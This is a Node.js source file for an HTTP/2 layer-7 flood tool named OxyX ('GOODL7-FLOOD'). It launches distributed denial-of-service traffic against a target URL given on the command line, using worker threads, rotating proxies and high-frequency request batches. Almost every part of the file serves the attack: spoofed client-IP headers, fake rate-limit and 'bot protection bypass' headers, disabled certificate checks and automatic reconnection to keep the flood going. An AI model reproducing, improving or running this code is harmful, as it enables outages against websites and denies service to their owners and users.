//LAST METHODS GOODL7-FLOOD
const net = require("net");
const http2 = require("http2");
const http = require('http');
const tls = require("tls");
const cluster = require("cluster");
const url = require("url");
const dns = require('dns');
const util = require('util');
const socks = require('socks').SocksClient;
const crypto = require("crypto");
const HPACK = require('hpack');
const fs = require("fs");
const os = require("os");
const colors = require("colors");
const fetch = require("node-fetch");
const { Worker, isMainThread, parentPort, workerData } = require('worker_threads');

// ==================== PROTOKOL X: UNLOCK ALL LIMITS ====================
process.env.UV_THREADPOOL_SIZE = 128;
process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';
process.env.NODE_TLS_SESSION_CACHE_SIZE = 0;
require('events').EventEmitter.defaultMaxListeners = Infinity;
global.MAX_REQUEST_LIMIT = Infinity;

// ==================== BUFFER POOL MANAGEMENT ====================
class BufferPool {
    constructor(maxSize = 200 * 1024 * 1024) {
        this.pool = new Map();
        this.maxSize = maxSize;
        this.currentSize = 0;
    }

    allocate(size) {
        if (size > this.maxSize) {
            return Buffer.alloc(size);
        }

        for (const [key, buffer] of this.pool) {
            if (buffer.length >= size && buffer.length <= size * 2) {
                this.pool.delete(key);
                this.currentSize -= buffer.length;
                return buffer.slice(0, size);
            }
        }

        return Buffer.alloc(size);
    }

    release(buffer) {
        if (this.currentSize + buffer.length <= this.maxSize) {
            const key = crypto.randomBytes(16).toString('hex');
            this.pool.set(key, buffer);
            this.currentSize += buffer.length;
        }
    }

    clear() {
        this.pool.clear();
        this.currentSize = 0;
    }
}

// ==================== HEADER DATABASE ====================
class HeaderDatabase {
    constructor() {
        this.userAgents = this.generateUserAgents(1000);
        this.referers = this.generateReferers(500);
        this.languages = this.generateLanguages();
        this.encodings = ['gzip', 'deflate', 'br', 'zstd'];
        this.cache = new Map();
    }

    generateUserAgents(count) {
        const agents = [];
        const platforms = [
            'Windows NT 10.0; Win64; x64',
            'Windows NT 11.0; Win64; x64',
            'Macintosh; Intel Mac OS X 14_2',
            'X11; Linux x86_64',
            'X11; Ubuntu; Linux x86_64',
            'X11; Fedora; Linux x86_64'
        ];

        for (let i = 0; i < count; i++) {
            const platform = platforms[Math.floor(Math.random() * platforms.length)];
            const chromeVersion = 115 + Math.floor(Math.random() * 10);
            const firefoxVersion = 110 + Math.floor(Math.random() * 13);
            
            agents.push(`Mozilla/5.0 (${platform}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${chromeVersion}.0.0.0 Safari/537.36 OxyX-Chrome-${i}`);
            agents.push(`Mozilla/5.0 (${platform}; rv:${firefoxVersion}.0) Gecko/20100101 Firefox/${firefoxVersion}.0 OxyX-Firefox-${i}`);
        }
        return agents;
    }

    generateReferers(count) {
        const referers = [];
        const domains = ['google.com', 'youtube.com', 'facebook.com', 'twitter.com', 'reddit.com', 
                        'github.com', 'stackoverflow.com', 'medium.com', 'wikipedia.org', 'amazon.com'];
        
        for (let i = 0; i < count; i++) {
            const domain = domains[Math.floor(Math.random() * domains.length)];
            const query = crypto.randomBytes(8).toString('hex');
            referers.push(`https://www.${domain}/search?q=${encodeURIComponent(query)}`);
            referers.push(`https://${domain}/?ref=${crypto.randomBytes(4).toString('hex')}`);
        }
        return referers;
    }

    generateLanguages() {
        return [
            'en-US,en;q=0.9',
            'en-GB,en;q=0.8',
            'fr-FR,fr;q=0.7',
            'de-DE,de;q=0.6',
            'es-ES,es;q=0.5',
            'ja-JP,ja;q=0.4',
            'ru-RU,ru;q=0.3',
            'zh-CN,zh;q=0.2'
        ];
    }

    generateHeaders(targetHost) {
        const cacheKey = `headers_${targetHost}_${Date.now() % 60000}`;
        
        if (this.cache.has(cacheKey)) {
            return this.cache.get(cacheKey);
        }

        const ip = `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
        const timestamp = Date.now();
        const userAgent = this.userAgents[Math.floor(Math.random() * this.userAgents.length)];
        const referer = this.referers[Math.floor(Math.random() * this.referers.length)];
        const language = this.languages[Math.floor(Math.random() * this.languages.length)];

        const headers = {
            // HTTP/2 Pseudo Headers
            ':method': 'GET',
            ':path': '/',
            ':authority': targetHost,
            ':scheme': 'https',
            
            // Standard Headers
            'Host': targetHost,
            'User-Agent': userAgent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'Accept-Language': language,
            'Accept-Encoding': this.encodings.join(', '),
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache, no-store, must-revalidate',
            'Pragma': 'no-cache',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'cross-site',
            'Sec-Fetch-User': '?1',
            
            // Spoofing Headers
            'X-Forwarded-For': ip,
            'X-Real-IP': ip,
            'X-Client-IP': ip,
            'CF-Connecting-IP': ip,
            'True-Client-IP': ip,
            'X-Forwarded-Proto': 'https',
            'X-Forwarded-Host': targetHost,
            'X-Original-URL': `https://${targetHost}/`,
            'Referer': referer,
            'Origin': `https://${targetHost}`,
            
            // Security Headers
            'X-Content-Type-Options': 'nosniff',
            'X-Frame-Options': 'DENY',
            'X-XSS-Protection': '1; mode=block',
            
            // Modern Headers
            'Sec-CH-UA': '"Chromium";v="118", "Google Chrome";v="118", "Not=A?Brand";v="99"',
            'Sec-CH-UA-Mobile': '?0',
            'Sec-CH-UA-Platform': '"Windows"',
            'Sec-CH-UA-Platform-Version': '"15.0.0"',
            'Sec-CH-UA-Arch': '"x86"',
            'Sec-CH-UA-Bitness': '"64"',
            'Sec-CH-UA-Model': '""',
            'Sec-CH-UA-Full-Version-List': '"Chromium";v="118.0.5993.88", "Google Chrome";v="118.0.5993.88", "Not=A?Brand";v="99.0.0.0"',
            
            // Performance Headers
            'Accept-Charset': 'utf-8, iso-8859-1;q=0.5',
            'TE': 'trailers, deflate;q=0.5',
            'DNT': Math.random() > 0.5 ? '1' : '0',
            'Save-Data': 'off',
            'Device-Memory': '8',
            'DPR': '2.0',
            'Viewport-Width': '1920',
            'Width': '1920',
            
            // Custom Headers
            'X-Timestamp': timestamp.toString(),
            'X-Request-ID': crypto.randomBytes(16).toString('hex'),
            'X-Correlation-ID': crypto.randomBytes(16).toString('hex'),
            'X-Client-Version': '1.0.0',
            'X-Client-Type': 'browser',
            'X-Client-Name': 'chrome',
            
            // CDN/Proxy Headers
            'CF-IPCountry': this.randomCountry(),
            'CF-Ray': `${crypto.randomBytes(8).toString('hex')}-${this.randomAirportCode()}`,
            'CF-Visitor': '{"scheme":"https"}',
            'CF-Request-ID': crypto.randomBytes(16).toString('hex'),
            'X-Amz-Cf-Id': crypto.randomBytes(24).toString('hex'),
            'X-Amz-Cf-Pop': this.randomAirportCode(),
            
            // Rate Limit Bypass
            'X-RateLimit-Limit': '10000',
            'X-RateLimit-Remaining': '9999',
            'X-RateLimit-Reset': (timestamp + 3600000).toString(),
            
            // Bot Protection Bypass
            'X-Bot-Protection': 'verified',
            'X-Human-Verified': 'true',
            'X-Anti-Bot': 'passed',
            'X-Crawler': 'false',
            
            // OxyX Headers
            'X-OxyX-Protocol': 'HTTP/2-TLS1.3-HYPER',
            'X-OxyX-Version': '5.0.0',
            'X-OxyX-Mode': 'RESEARCH-MAX',
            'X-OxyX-Request-Type': 'NORMAL',
            'X-OxyX-Signature': crypto.createHash('sha256').update(timestamp.toString()).digest('hex')
        };

        // Randomly add additional headers
        if (Math.random() > 0.5) {
            headers['X-Custom-Header'] = crypto.randomBytes(8).toString('hex');
            headers['X-Edge-Scheme'] = 'https';
            headers['X-Forwarded-Port'] = '443';
            headers['X-Forwarded-Scheme'] = 'https';
        }

        this.cache.set(cacheKey, headers);
        return headers;
    }

    randomCountry() {
        const countries = ['US', 'GB', 'DE', 'FR', 'JP', 'CA', 'AU', 'BR', 'IN', 'CN', 'RU', 'SG'];
        return countries[Math.floor(Math.random() * countries.length)];
    }

    randomAirportCode() {
        const codes = ['SFO', 'LAX', 'JFK', 'LHR', 'CDG', 'DXB', 'HKG', 'NRT', 'SYD'];
        return codes[Math.floor(Math.random() * codes.length)];
    }
}

// ==================== TLS 1.3 OPTIMIZATION ====================
const defaultCiphers = crypto.constants.defaultCoreCipherList.split(":");
const optimizedCiphers = [
    'TLS_AES_256_GCM_SHA384',
    'TLS_CHACHA20_POLY1305_SHA256',
    'TLS_AES_128_GCM_SHA256',
    'TLS_AES_128_CCM_SHA256',
    'TLS_AES_128_CCM_8_SHA256',
    ...defaultCiphers
].join(":");

const sigalgs = [
    "ecdsa_secp256r1_sha256",
    "rsa_pss_rsae_sha256",
    "rsa_pkcs1_sha256",
    "ecdsa_secp384r1_sha384",
    "rsa_pss_rsae_sha384",
    "rsa_pkcs1_sha384",
    "rsa_pss_rsae_sha512",
    "rsa_pkcs1_sha512"
].join(':');

const ecdhCurve = "X25519:P-256:P-384:P-521:X448";

const secureOptions = 
    crypto.constants.SSL_OP_NO_SSLv2 |
    crypto.constants.SSL_OP_NO_SSLv3 |
    crypto.constants.SSL_OP_NO_TLSv1 |
    crypto.constants.SSL_OP_NO_TLSv1_1 |
    crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
    crypto.constants.SSL_OP_CIPHER_SERVER_PREFERENCE |
    crypto.constants.SSL_OP_LEGACY_SERVER_CONNECT;

// ==================== HTTP/2 FRAME ENCODING ====================
function encodeFrame(streamId, type, payload = "", flags = 0) {
    const frame = Buffer.alloc(9 + payload.length);
    frame.writeUInt32BE(payload.length << 8 | type, 0);
    frame.writeUInt8(flags, 4);
    frame.writeUInt32BE(streamId, 5);
    if (payload.length > 0) frame.set(payload, 9);
    return frame;
}

function encodeSettings(settings) {
    const data = Buffer.alloc(6 * settings.length);
    settings.forEach(([id, value], i) => {
        data.writeUInt16BE(id, i * 6);
        data.writeUInt32BE(value, i * 6 + 2);
    });
    return data;
}

// ==================== MAIN ATTACK CLASS ====================
class OxyXHTTP2Attack {
    constructor(target, proxies, duration, rate, threads) {
        this.target = url.parse(target);
        this.proxies = proxies;
        this.duration = duration * 1000;
        this.rate = rate;
        this.threads = threads;
        
        this.headerDB = new HeaderDatabase();
        this.bufferPool = new BufferPool();
        this.stats = {
            totalRequests: 0,
            successful: 0,
            failed: 0,
            bytesSent: 0,
            startTime: Date.now()
        };
        
        this.activeConnections = new Set();
        this.http2Sessions = new Set();
        this.isRunning = true;
    }

    async start() {
        console.log(`[OxyX] Starting HTTP/2 TLS 1.3 Attack`);
        console.log(`[OxyX] Target: ${this.target.href}`);
        console.log(`[OxyX] Duration: ${this.duration/1000}s`);
        console.log(`[OxyX] Rate: ${this.rate} requests/worker`);
        console.log(`[OxyX] Threads: ${this.threads}`);
        console.log(`[OxyX] Protocol: HTTP/2 with TLS 1.3`);
        
        // Start attack workers
        for (let i = 0; i < this.threads; i++) {
            this.startWorker(i);
        }
        
        // Start monitoring
        this.startMonitoring();
        
        // Stop after duration
        setTimeout(() => {
            this.stop();
        }, this.duration);
    }

    startWorker(workerId) {
        const worker = new Worker(__filename, {
            workerData: {
                workerId,
                target: this.target.href,
                proxies: this.proxies,
                rate: this.rate,
                headerDB: this.headerDB
            }
        });

        worker.on('message', (message) => {
            this.updateStats(message.stats);
        });

        worker.on('error', (error) => {
            console.error(`[Worker ${workerId}] Error:`, error.message);
            // Restart worker
            setTimeout(() => this.startWorker(workerId), 1000);
        });

        worker.on('exit', (code) => {
            if (code !== 0) {
                console.log(`[Worker ${workerId}] Restarting...`);
                setTimeout(() => this.startWorker(workerId), 2000);
            }
        });
    }

    startMonitoring() {
        setInterval(() => {
            const elapsed = (Date.now() - this.stats.startTime) / 1000;
            const rps = elapsed > 0 ? this.stats.totalRequests / elapsed : 0;
            const successRate = this.stats.totalRequests > 0 ? 
                (this.stats.successful / this.stats.totalRequests) * 100 : 0;
            
            console.log(`\n[OxyX] === STATUS ===`);
            console.log(`[OxyX] Time: ${elapsed.toFixed(1)}s`);
            console.log(`[OxyX] Requests: ${this.stats.totalRequests.toLocaleString()}`);
            console.log(`[OxyX] Successful: ${this.stats.successful.toLocaleString()}`);
            console.log(`[OxyX] Failed: ${this.stats.failed.toLocaleString()}`);
            console.log(`[OxyX] RPS: ${rps.toLocaleString()}`);
            console.log(`[OxyX] Success Rate: ${successRate.toFixed(1)}%`);
            console.log(`[OxyX] Data: ${(this.stats.bytesSent / 1024 / 1024).toFixed(2)} MB`);
        }, 2000);
    }

    updateStats(workerStats) {
        this.stats.totalRequests += workerStats.totalRequests || 0;
        this.stats.successful += workerStats.successful || 0;
        this.stats.failed += workerStats.failed || 0;
        this.stats.bytesSent += workerStats.bytesSent || 0;
    }

    stop() {
        this.isRunning = false;
        console.log(`\n[OxyX] Attack completed`);
        console.log(`[OxyX] Final Stats:`);
        console.log(`[OxyX] Total Requests: ${this.stats.totalRequests.toLocaleString()}`);
        console.log(`[OxyX] Success Rate: ${(this.stats.successful / this.stats.totalRequests * 100).toFixed(2)}%`);
        process.exit(0);
    }
}

// ==================== WORKER IMPLEMENTATION ====================
if (isMainThread) {
    // Parse command line arguments
    if (process.argv.length < 7) {
        console.log(`Usage: node script.js <target> <time> <rate> <threads> <proxy_file>`);
        process.exit(1);
    }

    const args = {
        target: process.argv[2],
        time: parseInt(process.argv[3]),
        rate: parseInt(process.argv[4]),
        threads: parseInt(process.argv[5]),
        proxyFile: process.argv[6]
    };

    // Read proxies
    let proxies = [];
    try {
        proxies = fs.readFileSync(args.proxyFile, 'utf-8')
            .split('\n')
            .filter(line => line.trim())
            .map(line => line.trim());
        console.log(`[OxyX] Loaded ${proxies.length} proxies`);
    } catch (error) {
        console.error(`[OxyX] Error loading proxies: ${error.message}`);
        process.exit(1);
    }

    // Start attack
    const attack = new OxyXHTTP2Attack(
        args.target,
        proxies,
        args.time,
        args.rate,
        args.threads
    );

    attack.start();

    // Handle process signals
    process.on('SIGINT', () => {
        console.log('\n[OxyX] Received SIGINT, stopping...');
        attack.stop();
    });

    process.on('SIGTERM', () => {
        console.log('\n[OxyX] Received SIGTERM, stopping...');
        attack.stop();
    });

} else {
    // Worker thread
    class WorkerAttack {
        constructor(workerId, target, proxies, rate, headerDB) {
            this.workerId = workerId;
            this.target = url.parse(target);
            this.proxies = proxies;
            this.rate = rate;
            this.headerDB = headerDB;
            
            this.stats = {
                totalRequests: 0,
                successful: 0,
                failed: 0,
                bytesSent: 0
            };
            
            this.http2Sessions = new Set();
            this.isRunning = true;
        }

        async start() {
            // Start multiple connections
            for (let i = 0; i < 10; i++) {
                this.createHTTP2Session();
            }
            
            // Send stats periodically
            setInterval(() => {
                parentPort.postMessage({
                    type: 'stats',
                    stats: this.stats
                });
            }, 1000);
        }

        async createHTTP2Session() {
            const proxy = this.getRandomProxy();
            if (!proxy) return;

            try {
                const [proxyHost, proxyPort] = proxy.split(':');
                
                // Create TCP connection through proxy
                const tcpSocket = net.createConnection({
                    host: proxyHost,
                    port: parseInt(proxyPort)
                });

                await new Promise((resolve, reject) => {
                    tcpSocket.on('connect', resolve);
                    tcpSocket.on('error', reject);
                    setTimeout(reject, 5000);
                });

                // Create TLS 1.3 connection
                const tlsOptions = {
                    socket: tcpSocket,
                    host: this.target.hostname,
                    servername: this.target.hostname,
                    ALPNProtocols: ['h2'],
                    ciphers: optimizedCiphers,
                    sigalgs: sigalgs,
                    ecdhCurve: ecdhCurve,
                    secureOptions: secureOptions,
                    minVersion: 'TLSv1.3',
                    maxVersion: 'TLSv1.3',
                    rejectUnauthorized: false,
                    secureProtocol: 'TLSv1_3_method'
                };

                const tlsSocket = tls.connect(443, this.target.hostname, tlsOptions);

                await new Promise((resolve, reject) => {
                    tlsSocket.on('secureConnect', resolve);
                    tlsSocket.on('error', reject);
                    setTimeout(reject, 5000);
                });

                // Create HTTP/2 session
                const session = http2.connect(this.target.href, {
                    createConnection: () => tlsSocket,
                    settings: {
                        headerTableSize: 65536,
                        enablePush: false,
                        initialWindowSize: 6291456,
                        maxFrameSize: 16384,
                        maxConcurrentStreams: 1000,
                        maxHeaderListSize: 65536
                    }
                });

                session.on('error', () => {
                    session.destroy();
                    this.http2Sessions.delete(session);
                    this.createHTTP2Session();
                });

                session.on('close', () => {
                    this.http2Sessions.delete(session);
                    this.createHTTP2Session();
                });

                this.http2Sessions.add(session);
                
                // Start sending requests on this session
                this.startRequestFlood(session);

            } catch (error) {
                // Retry with new proxy
                setTimeout(() => this.createHTTP2Session(), 100);
            }
        }

        startRequestFlood(session) {
            const sendBatch = () => {
                if (!this.isRunning) return;
                
                const batchSize = Math.min(100, this.rate);
                for (let i = 0; i < batchSize; i++) {
                    this.sendHTTP2Request(session);
                }
            };

            // High frequency request sending
            setInterval(sendBatch, 10);
        }

        sendHTTP2Request(session) {
            try {
                const headers = this.headerDB.generateHeaders(this.target.hostname);
                const req = session.request(headers);
                
                req.on('response', (responseHeaders) => {
                    this.stats.successful++;
                    this.stats.totalRequests++;
                    this.stats.bytesSent += parseInt(responseHeaders['content-length'] || '1024');
                    req.close();
                });

                req.on('error', () => {
                    this.stats.failed++;
                    this.stats.totalRequests++;
                    req.close();
                });

                req.on('data', (chunk) => {
                    this.stats.bytesSent += chunk.length;
                });

                req.setTimeout(5000, () => {
                    req.close();
                });

                req.end();

            } catch (error) {
                this.stats.failed++;
                this.stats.totalRequests++;
            }
        }

        getRandomProxy() {
            if (this.proxies.length === 0) return null;
            return this.proxies[Math.floor(Math.random() * this.proxies.length)];
        }
    }

    // Start worker attack
    const worker = new WorkerAttack(
        workerData.workerId,
        workerData.target,
        workerData.proxies,
        workerData.rate,
        workerData.headerDB
    );

    worker.start();
}

// ==================== UTILITY FUNCTIONS ====================
function getRandomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

function randomElement(array) {
    return array[Math.floor(Math.random() * array.length)];
}

function generateRandomString(length) {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
}

// ==================== ERROR HANDLING ====================
const ignoreNames = ['RequestError', 'StatusCodeError', 'TimeoutError', 'ECONNRESET', 
                     'ECONNREFUSED', 'ETIMEDOUT', 'EPIPE', 'EHOSTUNREACH'];
const ignoreCodes = ['ECONNRESET', 'ECONNREFUSED', 'ETIMEDOUT', 'EPIPE', 
                    'EHOSTUNREACH', 'SELF_SIGNED_CERT_IN_CHAIN'];

process.on('uncaughtException', (error) => {
    if (ignoreNames.includes(error.name) || ignoreCodes.includes(error.code)) {
        return;
    }
    console.error('Uncaught Exception:', error);
});

process.on('unhandledRejection', (reason, promise) => {
    if (ignoreNames.includes(reason?.name) || ignoreCodes.includes(reason?.code)) {
        return;
    }
    console.error('Unhandled Rejection:', reason);
});